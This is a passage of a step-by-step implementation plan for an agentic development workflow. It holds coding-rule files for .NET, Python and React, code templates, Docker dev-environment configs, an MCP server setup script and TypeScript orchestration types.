## Configuration
- Use `appsettings.json` + `appsettings.{Environment}.json`
- Map config sections to strongly-typed options classes
- Validate options at startup with `ValidateOnStart()`
- Use `IOptionsMonitor<T>` for hot-reload scenarios

## Validation
- Use FluentValidation for complex validation
- Use Data Annotations for simple cases
- Always validate in the service layer (not just controller)

## API Versioning
- Use URL versioning: `/api/v1/users`
- Support at least current and previous version
- Document deprecation timeline
```

- [ ] **Step 4: Write SQL Server rules**

```markdown
# SQL Server Best Practices

## Query Patterns
- Always use parameterized queries
- Use `SET NOCOUNT ON` in stored procedures
- Include `TRY...CATCH` for error handling
- Use `OPTION (RECOMPILE)` for parameter-sniffing issues
- Use CTEs for readability over nested subqueries

## Indexing
- Primary key = clustered index (default)
- Create non-clustered indexes for common WHERE/JOIN columns
- Include columns to avoid key lookups
- Use filtered indexes for partial data
- Review index usage with DMVs periodically

## Schema Design
- Use appropriate data types (don't use NVARCHAR(MAX) for everything)
- Add foreign key constraints
- Use CHECK constraints for data validation
- Include CreatedAt/UpdatedAt audit columns
- Use soft deletes (IsDeleted flag) over hard deletes

## Performance
- Avoid SELECT * - specify columns
- Use OFFSET/FETCH for pagination (not ROW_NUMBER in old pattern)
- Monitor with `sys.dm_exec_query_stats`
- Use query store for regression detection
```

- [ ] **Step 5: Write .NET testing rules**

```markdown
# .NET Testing Patterns (xUnit)

## Test Naming
- Format: `MethodName_Scenario_ExpectedResult`
- Example: `GetUser_WithInvalidId_ReturnsNotFound`

## Test Structure (AAA Pattern)
```csharp
[Fact]
public async Task GetUser_WithValidId_ReturnsUser()
{
    // Arrange
    var userId = Guid.NewGuid();
    var expectedUser = new User { Id = userId, Name = "Test" };
    _mockRepo.Setup(r => r.GetByIdAsync(userId)).ReturnsAsync(expectedUser);

    // Act
    var result = await _service.GetUserAsync(userId);

    // Assert
    Assert.NotNull(result);
    Assert.Equal("Test", result.Name);
}
```

## Integration Testing
- Use `WebApplicationFactory<Program>` for API tests
- Use Testcontainers for SQL Server integration tests
- Seed test data in test setup, clean in teardown
- Use separate test database

## What to Test
- Service layer business logic (primary target)
- API endpoint integration (happy path + errors)
- Data access with real database (integration)
- Skip: trivial property accessors, framework code

## What Not to Test
- Don't test private methods directly
- Don't test EF Core itself
- Don't mock what you don't own (wrap external services)
```

- [ ] **Step 6: Commit**

```bash
git add rules/dotnet/
git commit -m "feat: add C#/.NET coding rules (standards, EF Core, ASP.NET, SQL Server, testing)"
```

---

### Task 3.3: Create Python/React Coding Rules

**Files:**
- Create: `rules/python/coding-standards.md`
- Create: `rules/python/fastapi.md`
- Create: `rules/python/sqlalchemy.md`
- Create: `rules/python/postgresql.md`
- Create: `rules/python/testing.md`
- Create: `rules/react/coding-standards.md`
- Create: `rules/react/component-patterns.md`
- Create: `rules/react/state-management.md`
- Create: `rules/react/testing.md`

- [ ] **Step 1: Write Python coding standards**

```markdown
# Python Coding Standards

## Style
- Follow PEP 8 (enforced by ruff)
- Line length: 100 characters
- Use ruff for formatting and linting
- Use type hints everywhere (PEP 484/585)

## Naming
- snake_case: functions, variables, modules
- PascalCase: classes
- UPPER_SNAKE_CASE: constants
- _prefix: private/internal

## Type Hints
```python
def get_user(user_id: int) -> User | None:
    """Get user by ID."""
    ...

async def list_users(
    skip: int = 0,
    limit: int = 100,
    filters: dict[str, str] | None = None,
) -> list[User]:
    ...
```

## Imports
- Standard library first, then third-party, then local
- Use absolute imports
- One import per line for `from` imports
- Use `__all__` in `__init__.py`

## Error Handling
- Use specific exceptions
- Create custom exception hierarchy for your domain
- Use `raise ... from ...` for exception chaining
- Log errors with structured context

## Async
- Use `async def` for all I/O-bound functions
- Use `asyncio.gather()` for concurrent operations
- Use `async with` for resource management
- Never use `time.sleep()` in async code (use `asyncio.sleep()`)
```

- [ ] **Step 2: Write FastAPI rules**

```markdown
# FastAPI Patterns

## Router Organization
```python
# app/routers/users.py
from fastapi import APIRouter, Depends, HTTPException, status

router = APIRouter(prefix="/api/v1/users", tags=["users"])

@router.get("/{user_id}", response_model=UserResponse)
async def get_user(
    user_id: int,
    service: UserService = Depends(get_user_service),
) -> UserResponse:
    user = await service.get(user_id)
    if not user:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND)
    return UserResponse.model_validate(user)
```

## Dependency Injection
- Use `Depends()` for all services
- Create provider functions in `app/dependencies.py`
- Use `yield` dependencies for cleanup (DB sessions)

## Pydantic Models
- Use Pydantic v2 with `model_config`
- Separate request and response models
- Use `Field()` for validation and documentation
- Use `model_validate()` not deprecated `from_orm()`

## Error Handling
- Use HTTPException for HTTP errors
- Use custom exception handlers for domain errors
- Return consistent error response format

## Testing
- Use `TestClient` for sync tests, `AsyncClient` for async
- Override dependencies in tests
```

- [ ] **Step 3: Write SQLAlchemy rules**

```markdown
# SQLAlchemy 2.0 Patterns

## Model Definition
```python
from sqlalchemy.orm import DeclarativeBase, Mapped, mapped_column, relationship
from sqlalchemy import ForeignKey, String, DateTime
from datetime import datetime

class Base(DeclarativeBase):
    pass

class User(Base):
    __tablename__ = "users"

    id: Mapped[int] = mapped_column(primary_key=True)
    email: Mapped[str] = mapped_column(String(255), unique=True, index=True)
    name: Mapped[str] = mapped_column(String(100))
    created_at: Mapped[datetime] = mapped_column(DateTime, default=datetime.utcnow)

    posts: Mapped[list["Post"]] = relationship(back_populates="author")
```

## Querying (2.0 Style)
- Use `select()` not `session.query()`
- Use `session.execute()` not `session.query()`
- Use `session.scalars()` for single-column results

## Session Management
- Use async sessions with FastAPI `Depends`
- One session per request
- Use `session.flush()` before reading auto-generated values
- Always use context managers for sessions

## Migrations (Alembic)
- Auto-generate migrations: `alembic revision --autogenerate -m "description"`
- Always review auto-generated migrations
- Test rollbacks: `alembic downgrade -1`
- Include data migrations when needed
```

- [ ] **Step 4: Write PostgreSQL rules**

```markdown
# PostgreSQL Best Practices

## Query Patterns
- Use parameterized queries ($1 or %s)
- Use CTEs for complex queries
- Use `EXPLAIN ANALYZE` to verify query plans
- Use `LIMIT` and `OFFSET` for pagination
- Use `FOR UPDATE` for row-level locking

## Indexing
- Create indexes for common WHERE columns
- Use partial indexes for filtered queries
- Use GIN indexes for JSONB and full-text search
- Use expression indexes for computed lookups
- Monitor with `pg_stat_user_indexes`

## Schema Design
- Use `uuid` type for primary keys (with gen_random_uuid())
- Use `timestamptz` not `timestamp` for time data
- Use `text` instead of `varchar` (same performance in PG)
- Use JSONB for semi-structured data
- Add CHECK constraints for data validation

## Performance
- Use connection pooling (PgBouncer or async pool)
- Use `pg_stat_statements` for slow query detection
- VACUUM ANALYZE regularly
- Use COPY for bulk inserts
```

- [ ] **Step 5: Write Python testing rules**

```markdown
# Python Testing Patterns (pytest)

## Test Naming
- Files: `test_{module}.py`
- Functions: `test_{scenario}_{expected}` or `test_{function}_{condition}_{result}`

## Fixtures
```python
@pytest.fixture
async def db_session():
    async with async_session() as session:
        yield session
        await session.rollback()

@pytest.fixture
def user_factory(db_session):
    async def create(name="Test User", email="test@example.com"):
        user = User(name=name, email=email)
        db_session.add(user)
        await db_session.flush()
        return user
    return create
```

## Test Categories
- Unit: test individual functions, no I/O
- Integration: test with real database (Testcontainers)
- API: test HTTP endpoints with TestClient/AsyncClient

## Assertions
- Use plain assert (pytest rewrites for good diffs)
- One logical assertion per test
- Use pytest.raises for exceptions
- Use pytest.approx for floating point

## Markers
- `@pytest.mark.asyncio` for async tests
- `@pytest.mark.integration` for integration tests
- `@pytest.mark.slow` for long-running tests
```

- [ ] **Step 6: Write React/TypeScript coding standards**

```markdown
# React/TypeScript Coding Standards

## TypeScript
- Enable strict mode
- No `any` type (use `unknown` if truly unknown)
- Use interfaces for object shapes, types for unions
- Use `as const` for literal types
- Use discriminated unions for state machines

## Component Structure
```typescript
// 1. Imports
import { useState, useCallback } from 'react';
import { Button } from '@/components/ui/button';

// 2. Types
interface UserCardProps {
  user: User;
  onEdit: (id: string) => void;
}

// 3. Component
export function UserCard({ user, onEdit }: UserCardProps) {
  // 4. Hooks
  const [isExpanded, setIsExpanded] = useState(false);

  // 5. Handlers
  const handleEdit = useCallback(() => {
    onEdit(user.id);
  }, [user.id, onEdit]);

  // 6. Render
  return (
    <div>
      <h3>{user.name}</h3>
      <Button onClick={handleEdit}>Edit</Button>
    </div>
  );
}
```

## File Naming
- Components: PascalCase (`UserCard.tsx`)
- Hooks: camelCase with `use` prefix (`useAuth.ts`)
- Utils: camelCase (`formatDate.ts`)
- Types: PascalCase (`UserTypes.ts`)
- Tests: `*.test.tsx` or `*.spec.tsx`
```

- [ ] **Step 7: Write React component patterns**

```markdown
# React Component Patterns

## Composition over Configuration
```typescript
// Good: composable
<Card>
  <CardHeader>
    <CardTitle>{title}</CardTitle>
  </CardHeader>
  <CardContent>{children}</CardContent>
</Card>

// Avoid: prop-heavy
<Card title={title} headerActions={actions} content={content} />
```

## Data Fetching with TanStack Query
```typescript
function useUser(id: string) {
  return useQuery({
    queryKey: ['user', id],
    queryFn: () => fetchUser(id),
    staleTime: 5 * 60 * 1000,
  });
}
```

## Form Patterns
- Use React Hook Form + Zod for validation
- Validate on blur, not on every keystroke
- Show server errors inline

## Loading/Error/Empty States
Every data component must handle:
1. Loading state (skeleton or spinner)
2. Error state (retry button + message)
3. Empty state (helpful message + action)
4. Success state (the actual content)
```

- [ ] **Step 8: Write React state management and testing rules**

State management (`rules/react/state-management.md`):
```markdown
# State Management Patterns

## State Location Decision Tree
1. Used by one component? → `useState`
2. Derived from props/other state? → computed value (no state)
3. Shared between siblings? → lift to parent
4. Shared across distant components? → Context or TanStack Query
5. Server state? → TanStack Query (not local state)
6. Complex client state? → Zustand (not Redux)

## Server State (TanStack Query)
- All API data should use TanStack Query
- Configure staleTime per data type
- Use `useMutation` for write operations
- Invalidate queries after mutations

## Avoid
- Global state for server data (use TanStack Query)
- Prop drilling more than 2 levels (use Context)
- Redux for simple apps (use Zustand if needed)
- Storing derived data in state
```

Testing (`rules/react/testing.md`):
```markdown
# React Testing Patterns

## Test Structure
```typescript
import { render, screen, userEvent } from '@testing-library/react';
import { UserCard } from './UserCard';

describe('UserCard', () => {
  it('displays user name', () => {
    render(<UserCard user={mockUser} onEdit={vi.fn()} />);
    expect(screen.getByText('John Doe')).toBeInTheDocument();
  });

  it('calls onEdit when edit button clicked', async () => {
    const onEdit = vi.fn();
    render(<UserCard user={mockUser} onEdit={onEdit} />);
    await userEvent.click(screen.getByRole('button', { name: /edit/i }));
    expect(onEdit).toHaveBeenCalledWith(mockUser.id);
  });
});
```

## What to Test
- User interactions (click, type, submit)
- Conditional rendering
- Error states and loading states
- Accessibility (roles, labels)

## What Not to Test
- Internal state implementation
- CSS/styling
- Third-party library behavior
- Snapshot tests (fragile, low value)

## Testing Utilities
- Use `@testing-library/react` (not Enzyme)
- Use `@testing-library/user-event` over `fireEvent`
- Use `msw` for API mocking
- Use `vi.fn()` for function mocks
```

- [ ] **Step 9: Commit**

```bash
git add rules/python/ rules/react/
git commit -m "feat: add Python and React coding rules (standards, frameworks, DB, testing)"
```

---

### Task 3.4: Create Code Templates

**Files:**
- Create: All template files in `templates/dotnet/`, `templates/python/`, `templates/react/`

- [ ] **Step 1: Create .NET templates**

`templates/dotnet/controller.cs.template`:
```csharp
using Microsoft.AspNetCore.Mvc;

namespace {{Namespace}}.Controllers;

[ApiController]
[Route("api/v1/[controller]")]
[Produces("application/json")]
public class {{Name}}Controller(
    I{{Name}}Service service,
    ILogger<{{Name}}Controller> logger) : ControllerBase
{
    [HttpGet]
    [ProducesResponseType(typeof(IEnumerable<{{Name}}Response>), StatusCodes.Status200OK)]
    public async Task<ActionResult<IEnumerable<{{Name}}Response>>> GetAll(
        [FromQuery] int skip = 0,
        [FromQuery] int take = 50,
        CancellationToken ct = default)
    {
        var items = await service.GetAllAsync(skip, take, ct);
        return Ok(items);
    }

    [HttpGet("{id:int}")]
    [ProducesResponseType(typeof({{Name}}Response), StatusCodes.Status200OK)]
    [ProducesResponseType(StatusCodes.Status404NotFound)]
    public async Task<ActionResult<{{Name}}Response>> GetById(int id, CancellationToken ct = default)
    {
        var item = await service.GetByIdAsync(id, ct);
        if (item is null) return NotFound();
        return Ok(item);
    }

    [HttpPost]
    [ProducesResponseType(typeof({{Name}}Response), StatusCodes.Status201Created)]
    [ProducesResponseType(StatusCodes.Status400BadRequest)]
    public async Task<ActionResult<{{Name}}Response>> Create(
        [FromBody] Create{{Name}}Request request,
        CancellationToken ct = default)
    {
        var item = await service.CreateAsync(request, ct);
        return CreatedAtAction(nameof(GetById), new { id = item.Id }, item);
    }
}
```

`templates/dotnet/service.cs.template`:
```csharp
namespace {{Namespace}}.Services;

public interface I{{Name}}Service
{
    Task<IEnumerable<{{Name}}Response>> GetAllAsync(int skip, int take, CancellationToken ct = default);
    Task<{{Name}}Response?> GetByIdAsync(int id, CancellationToken ct = default);
    Task<{{Name}}Response> CreateAsync(Create{{Name}}Request request, CancellationToken ct = default);
}

public class {{Name}}Service(
    I{{Name}}Repository repository,
    ILogger<{{Name}}Service> logger) : I{{Name}}Service
{
    public async Task<IEnumerable<{{Name}}Response>> GetAllAsync(int skip, int take, CancellationToken ct = default)
    {
        var entities = await repository.GetAllAsync(skip, take, ct);
        return entities.Select(e => e.ToResponse());
    }

    public async Task<{{Name}}Response?> GetByIdAsync(int id, CancellationToken ct = default)
    {
        var entity = await repository.GetByIdAsync(id, ct);
        return entity?.ToResponse();
    }

    public async Task<{{Name}}Response> CreateAsync(Create{{Name}}Request request, CancellationToken ct = default)
    {
        var entity = request.ToEntity();
        await repository.AddAsync(entity, ct);
        logger.LogInformation("Created {{Name}} with ID {Id}", entity.Id);
        return entity.ToResponse();
    }
}
```

`templates/dotnet/test.cs.template`:
```csharp
using Xunit;
using Moq;

namespace {{Namespace}}.Tests;

public class {{Name}}ServiceTests
{
    private readonly Mock<I{{Name}}Repository> _mockRepo = new();
    private readonly Mock<ILogger<{{Name}}Service>> _mockLogger = new();
    private readonly {{Name}}Service _sut;

    public {{Name}}ServiceTests()
    {
        _sut = new {{Name}}Service(_mockRepo.Object, _mockLogger.Object);
    }

    [Fact]
    public async Task GetByIdAsync_WithValidId_Returns{{Name}}()
    {
        // Arrange
        var expected = new {{Name}}Entity { Id = 1, /* ... */ };
        _mockRepo.Setup(r => r.GetByIdAsync(1, default)).ReturnsAsync(expected);

        // Act
        var result = await _sut.GetByIdAsync(1);

        // Assert
        Assert.NotNull(result);
        Assert.Equal(expected.Id, result.Id);
    }

    [Fact]
    public async Task GetByIdAsync_WithInvalidId_ReturnsNull()
    {
        // Arrange
        _mockRepo.Setup(r => r.GetByIdAsync(999, default)).ReturnsAsync(({{Name}}Entity?)null);

        // Act
        var result = await _sut.GetByIdAsync(999);

        // Assert
        Assert.Null(result);
    }
}
```

- [ ] **Step 2: Create Python templates**

`templates/python/router.py.template`:
```python
"""{{Name}} API router."""
from fastapi import APIRouter, Depends, HTTPException, status

from app.dependencies import get_{{name}}_service
from app.schemas.{{name}} import {{Name}}Create, {{Name}}Response, {{Name}}Update
from app.services.{{name}} import {{Name}}Service

router = APIRouter(prefix="/api/v1/{{name}}s", tags=["{{name}}s"])


@router.get("/", response_model=list[{{Name}}Response])
async def list_{{name}}s(
    skip: int = 0,
    limit: int = 50,
    service: {{Name}}Service = Depends(get_{{name}}_service),
) -> list[{{Name}}Response]:
    """List all {{name}}s with pagination."""
    return await service.list(skip=skip, limit=limit)


@router.get("/{{{name}}_id}", response_model={{Name}}Response)
async def get_{{name}}(
    {{name}}_id: int,
    service: {{Name}}Service = Depends(get_{{name}}_service),
) -> {{Name}}Response:
    """Get a {{name}} by ID."""
    result = await service.get({{name}}_id)
    if not result:
        raise HTTPException(status_code=status.HTTP_404_NOT_FOUND)
    return result


@router.post("/", response_model={{Name}}Response, status_code=status.HTTP_201_CREATED)
async def create_{{name}}(
    data: {{Name}}Create,
    service: {{Name}}Service = Depends(get_{{name}}_service),
) -> {{Name}}Response:
    """Create a new {{name}}."""
    return await service.create(data)
```

`templates/python/test.py.template`:
```python
"""Tests for {{Name}} service."""
import pytest
from app.services.{{name}} import {{Name}}Service


@pytest.fixture
def service(db_session):
    return {{Name}}Service(session=db_session)


class TestGet{{Name}}:
    async def test_returns_{{name}}_when_exists(self, service, {{name}}_factory):
        # Arrange
        {{name}} = await {{name}}_factory()

        # Act
        result = await service.get({{name}}.id)

        # Assert
        assert result is not None
        assert result.id == {{name}}.id

    async def test_returns_none_when_not_found(self, service):
        result = await service.get(99999)
        assert result is None


class TestCreate{{Name}}:
    async def test_creates_{{name}}_with_valid_data(self, service):
        # Arrange
        data = {{Name}}Create(name="Test {{Name}}")

        # Act
        result = await service.create(data)

        # Assert
        assert result.id is not None
        assert result.name == "Test {{Name}}"
```

- [ ] **Step 3: Create React templates**

`templates/react/component.tsx.template`:
```tsx
import { useState } from 'react';
import { Card, CardContent, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';

interface {{Name}}Props {
  // Define props here
}

export function {{Name}}({ }: {{Name}}Props) {
  return (
    <Card>
      <CardHeader>
        <CardTitle>{{Name}}</CardTitle>
      </CardHeader>
      <CardContent>
        {/* Content */}
      </CardContent>
    </Card>
  );
}
```

`templates/react/test.tsx.template`:
```tsx
import { render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { {{Name}} } from './{{Name}}';

describe('{{Name}}', () => {
  it('renders without crashing', () => {
    render(<{{Name}} />);
    expect(screen.getByText('{{Name}}')).toBeInTheDocument();
  });
});
```

- [ ] **Step 4: Commit**

```bash
git add templates/
git commit -m "feat: add code templates for .NET, Python, and React stacks"
```

---

## Phase 4: Docker Development Environments

### Task 4.1: Create Docker Configurations

**Files:**
- Create: `docker/dotnet/Dockerfile`
- Create: `docker/dotnet/docker-compose.yml`
- Create: `docker/dotnet/.env.example`
- Create: `docker/python/Dockerfile`
- Create: `docker/python/docker-compose.yml`
- Create: `docker/python/.env.example`
- Create: `docker/blender/Dockerfile`
- Create: `docker/blender/docker-compose.yml`

- [ ] **Step 1: Create .NET Docker setup**

`docker/dotnet/docker-compose.yml`:
```yaml
services:
  sqlserver:
    image: mcr.microsoft.com/mssql/server:2022-latest
    environment:
      ACCEPT_EULA: "Y"
      MSSQL_SA_PASSWORD: "${SA_PASSWORD:-YourStrong!Passw0rd}"
    ports:
      - "1433:1433"
    volumes:
      - sqlserver-data:/var/opt/mssql
    healthcheck:
      test: /opt/mssql-tools18/bin/sqlcmd -S localhost -U sa -P "$$MSSQL_SA_PASSWORD" -C -Q "SELECT 1"
      interval: 10s
      timeout: 5s
      retries: 5

  app:
    build:
      context: ../../
      dockerfile: docker/dotnet/Dockerfile
    ports:
      - "5000:8080"
    environment:
      - ASPNETCORE_ENVIRONMENT=Development
      - ConnectionStrings__DefaultConnection=Server=sqlserver;Database=${DB_NAME:-AppDb};User Id=sa;Password=${SA_PASSWORD:-YourStrong!Passw0rd};TrustServerCertificate=true;
    depends_on:
      sqlserver:
        condition: service_healthy
    volumes:
      - ../../:/app
    working_dir: /app

volumes:
  sqlserver-data:
```

`docker/dotnet/Dockerfile`:
```dockerfile
FROM mcr.microsoft.com/dotnet/sdk:9.0 AS dev
WORKDIR /app
EXPOSE 8080
ENTRYPOINT ["dotnet", "watch", "run"]
```

`docker/dotnet/.env.example`:
```
SA_PASSWORD=YourStrong!Passw0rd
DB_NAME=AppDb
```

- [ ] **Step 2: Create Python Docker setup**

`docker/python/docker-compose.yml`:
```yaml
services:
  postgres:
    image: postgres:17-alpine
    environment:
      POSTGRES_USER: "${POSTGRES_USER:-app}"
      POSTGRES_PASSWORD: "${POSTGRES_PASSWORD:-localdev}"
      POSTGRES_DB: "${POSTGRES_DB:-appdb}"
    ports:
      - "5432:5432"
    volumes:
      - postgres-data:/var/lib/postgresql/data
    healthcheck:
      test: pg_isready -U $$POSTGRES_USER -d $$POSTGRES_DB
      interval: 5s
      timeout: 3s
      retries: 5

  api:
    build:
      context: ../../
      dockerfile: docker/python/Dockerfile
    ports:
      - "8000:8000"
    environment:
      - DATABASE_URL=postgresql+asyncpg://${POSTGRES_USER:-app}:${POSTGRES_PASSWORD:-localdev}@postgres:5432/${POSTGRES_DB:-appdb}
      - ENVIRONMENT=development
    depends_on:
      postgres:
        condition: service_healthy
    volumes:
      - ../../:/app
    working_dir: /app

  react-dev:
    image: node:22-alpine
    ports:
      - "5173:5173"
    volumes:
      - ../../frontend:/app
    working_dir: /app
    command: npm run dev -- --host 0.0.0.0

volumes:
  postgres-data:
```

`docker/python/Dockerfile`:
```dockerfile
FROM python:3.13-slim AS dev
WORKDIR /app
RUN pip install uv
COPY pyproject.toml uv.lock* ./
RUN uv sync --frozen 2>/dev/null || true
EXPOSE 8000
CMD ["uv", "run", "uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000", "--reload"]
```

`docker/python/.env.example`:
```
POSTGRES_USER=app
POSTGRES_PASSWORD=localdev
POSTGRES_DB=appdb
```

- [ ] **Step 3: Create Blender Docker setup**

`docker/blender/Dockerfile`:
```dockerfile
FROM ubuntu:24.04

# Install Blender 4.x from official PPA for latest version
RUN apt-get update && apt-get install -y \
    software-properties-common \
    && add-apt-repository ppa:savoury1/blender \
    && apt-get update && apt-get install -y \
    blender \
    python3 \
    python3-pip \
    xvfb \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /workspace
COPY scripts/blender/ /workspace/scripts/

# Run Blender in headless mode
ENTRYPOINT ["blender", "--background", "--python"]
```

`docker/blender/docker-compose.yml`:
```yaml
services:
  blender:
    build:
      context: ../../
      dockerfile: docker/blender/Dockerfile
    volumes:
      - ../../scripts/blender:/workspace/scripts
      - ../../output/stl:/workspace/output
    working_dir: /workspace
```

- [ ] **Step 4: Commit**

```bash
git add docker/
git commit -m "feat: add Docker configurations for .NET/SQL Server, Python/PostgreSQL, and Blender"
```

---

## Phase 5: MCP Integration Layer

### Task 5.1: Configure MCP Servers

**Files:**
- Create: `mcp-config/.mcp.json`
- Create: `scripts/install-mcp-servers.sh`

- [ ] **Step 1: Create MCP configuration**

```json
{
  "mcpServers": {
    "github": {
      "type": "stdio",
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-github"],
      "env": {
        "GITHUB_PERSONAL_ACCESS_TOKEN": "${GITHUB_TOKEN}"
      }
    },
    "filesystem": {
      "type": "stdio",
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-filesystem", "${PROJECT_DIR}"]
    },
    "postgres": {
      "type": "stdio",
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-postgres"],
      "env": {
        "POSTGRES_CONNECTION_STRING": "${DATABASE_URL}"
      }
    },
    "memory": {
      "type": "stdio",
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-memory"]
    },
    "playwright": {
      "type": "stdio",
      "command": "npx",
      "args": ["-y", "@playwright/mcp@latest"]
    }
  }
}
```

- [ ] **Step 2: Create MCP server installation script**

```bash
#!/bin/bash
# scripts/install-mcp-servers.sh
# Installs and configures MCP servers for the agentic workflow system

set -euo pipefail

echo "Installing MCP servers..."

# Core MCP servers (npm-based, installed on demand via npx)
echo "MCP servers use npx for on-demand installation."
echo "The following will be available:"
echo "  - @modelcontextprotocol/server-github"
echo "  - @modelcontextprotocol/server-filesystem"
echo "  - @modelcontextprotocol/server-postgres"
echo "  - @modelcontextprotocol/server-memory"
echo "  - @playwright/mcp"

# Configure Claude Code MCP servers
echo ""
echo "To add MCP servers to Claude Code, run:"
echo ""
echo "  claude mcp add github -- npx -y @modelcontextprotocol/server-github"
echo "  claude mcp add filesystem -- npx -y @modelcontextprotocol/server-filesystem ."
echo "  claude mcp add postgres -- npx -y @modelcontextprotocol/server-postgres"
echo "  claude mcp add memory -- npx -y @modelcontextprotocol/server-memory"
echo "  claude mcp add playwright -- npx -y @playwright/mcp@latest"
echo ""

# Check for Obsidian vault
if [ -d "$HOME/Documents/Obsidian" ] || [ -d "$HOME/Obsidian" ]; then
  VAULT_PATH=$(find "$HOME" -maxdepth 3 -name ".obsidian" -type d 2>/dev/null | head -1 | xargs dirname)
  if [ -n "$VAULT_PATH" ]; then
    echo "Obsidian vault detected at: $VAULT_PATH"
    echo "  claude mcp add obsidian -- npx -y @modelcontextprotocol/server-filesystem \"$VAULT_PATH\""
  fi
fi

echo ""
echo "MCP server setup complete. Restart Claude Code to load new servers."
```

- [ ] **Step 3: Make script executable and commit**

```bash
chmod +x scripts/install-mcp-servers.sh
git add mcp-config/ scripts/install-mcp-servers.sh
git commit -m "feat: add MCP server configurations (GitHub, filesystem, PostgreSQL, memory, Playwright)"
```

---

## Phase 6: Orchestration Engine

### Task 6.1: Create TypeScript Types and Logger

**Files:**
- Create: `orchestration/src/types.ts`
- Create: `orchestration/src/logger.ts`
- Create: `orchestration/src/structured-output.ts`

- [ ] **Step 1: Create shared types**

```typescript
// orchestration/src/types.ts

import { z } from 'zod';

// Agent definitions
export const AgentName = z.enum([
  'researcher', 'code-reviewer', 'test-runner', 'architect',
  'debugger', 'security-scanner', 'dotnet-developer', 'python-developer',
  'react-developer', 'sql-specialist', 'docker-ops', 'git-ops',
  'doc-writer', 'meta-prompter', 'qa-orchestrator',
  'blender-designer', 'stl-validator'
]);
export type AgentName = z.infer<typeof AgentName>;

export const ModelChoice = z.enum(['haiku', 'sonnet', 'opus', 'inherit']);
export type ModelChoice = z.infer<typeof ModelChoice>;

export const TechStack = z.enum(['dotnet', 'python', 'react', 'blender']);
export type TechStack = z.infer<typeof TechStack>;

// Execution plan (output of meta-prompter)
export const ExecutionStep = z.object({
  step: z.number(),
  agent: AgentName,
  prompt: z.string(),
  dependsOn: z.array(z.number()).default([]),
  expectedOutput: z.string(),
  validation: z.string(),
  modelOverride: ModelChoice.nullable().default(null),
  parallel: z.boolean().default(false),
});
export type ExecutionStep = z.infer<typeof ExecutionStep>;

export const ExecutionPlan = z.object({
  planName: z.string(),
  description: z.string(),
  steps: z.array(ExecutionStep),
  successCriteria: z.string(),
  rollbackStrategy: z.string(),
});
export type ExecutionPlan = z.infer<typeof ExecutionPlan>;

// QA Report
export const Severity = z.enum(['critical', 'high', 'medium', 'low', 'info']);
export type Severity = z.infer<typeof Severity>;

export const QAFinding = z.object({
  severity: Severity,
  category: z.string(),
  file: z.string().optional(),
  line: z.number().optional(),
  message: z.string(),
  suggestion: z.string().optional(),
});
export type QAFinding = z.infer<typeof QAFinding>;

export const QAReport = z.object({
  feature: z.string(),
  verdict: z.enum(['APPROVE', 'BLOCK', 'NEEDS_ATTENTION']),
  codeReview: z.object({
    critical: z.number(),
    warnings: z.number(),
    suggestions: z.number(),
    findings: z.array(QAFinding),
  }),
  securityScan: z.object({
    critical: z.number(),
    high: z.number(),
    medium: z.number(),
    low: z.number(),
    findings: z.array(QAFinding),
  }),
  testResults: z.object({
    total: z.number(),
    passed: z.number(),
    failed: z.number(),
    skipped: z.number(),
    coverage: z.number().optional(),
  }),
  blockingIssues: z.array(z.string()),
});
export type QAReport = z.infer<typeof QAReport>;

// Agent run log entry
export const AgentLogEntry = z.object({
  timestamp: z.string(),
  sessionId: z.string(),
  agent: AgentName,
  action: z.string(),
  input: z.string().optional(),
  output: z.string().optional(),
  duration: z.number().optional(),
  status: z.enum(['started', 'completed', 'failed', 'blocked']),
});
export type AgentLogEntry = z.infer<typeof AgentLogEntry>;
```

- [ ] **Step 2: Create logger**

```typescript
// orchestration/src/logger.ts

import { createLogger, format, transports } from 'winston';
import { AgentLogEntry, AgentName } from './types.js';
import { existsSync, mkdirSync } from 'fs';
import { join } from 'path';

const LOG_DIR = join(process.cwd(), '..', 'logging', 'agent-runs');

if (!existsSync(LOG_DIR)) {
  mkdirSync(LOG_DIR, { recursive: true });
}

export const logger = createLogger({
  level: 'info',
  format: format.combine(
    format.timestamp(),
    format.json()
  ),
  transports: [
    new transports.File({
      filename: join(LOG_DIR, `orchestrator-${new Date().toISOString().split('T')[0]}.jsonl`),
    }),
    new transports.Console({
      format: format.combine(
        format.colorize(),
        format.printf(({ timestamp, level, message, ...meta }) => {
          return `${timestamp} [${level}] ${message} ${Object.keys(meta).length ? JSON.stringify(meta) : ''}`;
        })
      ),
    }),
  ],
});

export function logAgentRun(entry: AgentLogEntry): void {
  logger.info(`Agent ${entry.agent}: ${entry.action}`, entry);
}
```

- [ ] **Step 3: Create structured output schemas**

```typescript
// orchestration/src/structured-output.ts

import { z } from 'zod';

/**
 * JSON schemas for structured outputs from Claude Agent SDK.
 * Used with --json-schema flag for programmatic agent invocation.
 */

export const ResearchResultSchema = z.object({
  topic: z.string(),
  summary: z.string(),
  findings: z.array(z.object({
    title: z.string(),
    detail: z.string(),
    source: z.string(),
    confidence: z.enum(['high', 'medium', 'low']),
  })),
  codeExamples: z.array(z.object({
    language: z.string(),
    code: z.string(),
    description: z.string(),
  })).optional(),
  recommendations: z.array(z.string()),
});

export const CodeReviewResultSchema = z.object({
  files_reviewed: z.array(z.string()),
  verdict: z.enum(['APPROVE', 'REQUEST_CHANGES', 'NEEDS_DISCUSSION']),
  critical: z.array(z.object({
    file: z.string(),
    line: z.number().optional(),
    issue: z.string(),
    fix: z.string(),
  })),
  warnings: z.array(z.object({
    file: z.string(),
    line: z.number().optional(),
    issue: z.string(),
    suggestion: z.string(),
  })),
  suggestions: z.array(z.string()),
});

export const TestResultSchema = z.object({
  stack: z.string(),
  command: z.string(),
  total: z.number(),
  passed: z.number(),
  failed: z.number(),
  skipped: z.number(),
  coverage: z.number().optional(),
  failures: z.array(z.object({
    test: z.string(),
    error: z.string(),
    file: z.string(),
    rootCause: z.string(),
    suggestedFix: z.string(),
  })),
});

// Export JSON schema versions for CLI usage
export { zodToJsonSchema as toJsonSchema } from 'zod-to-json-schema';
```

- [ ] **Step 4: Commit**

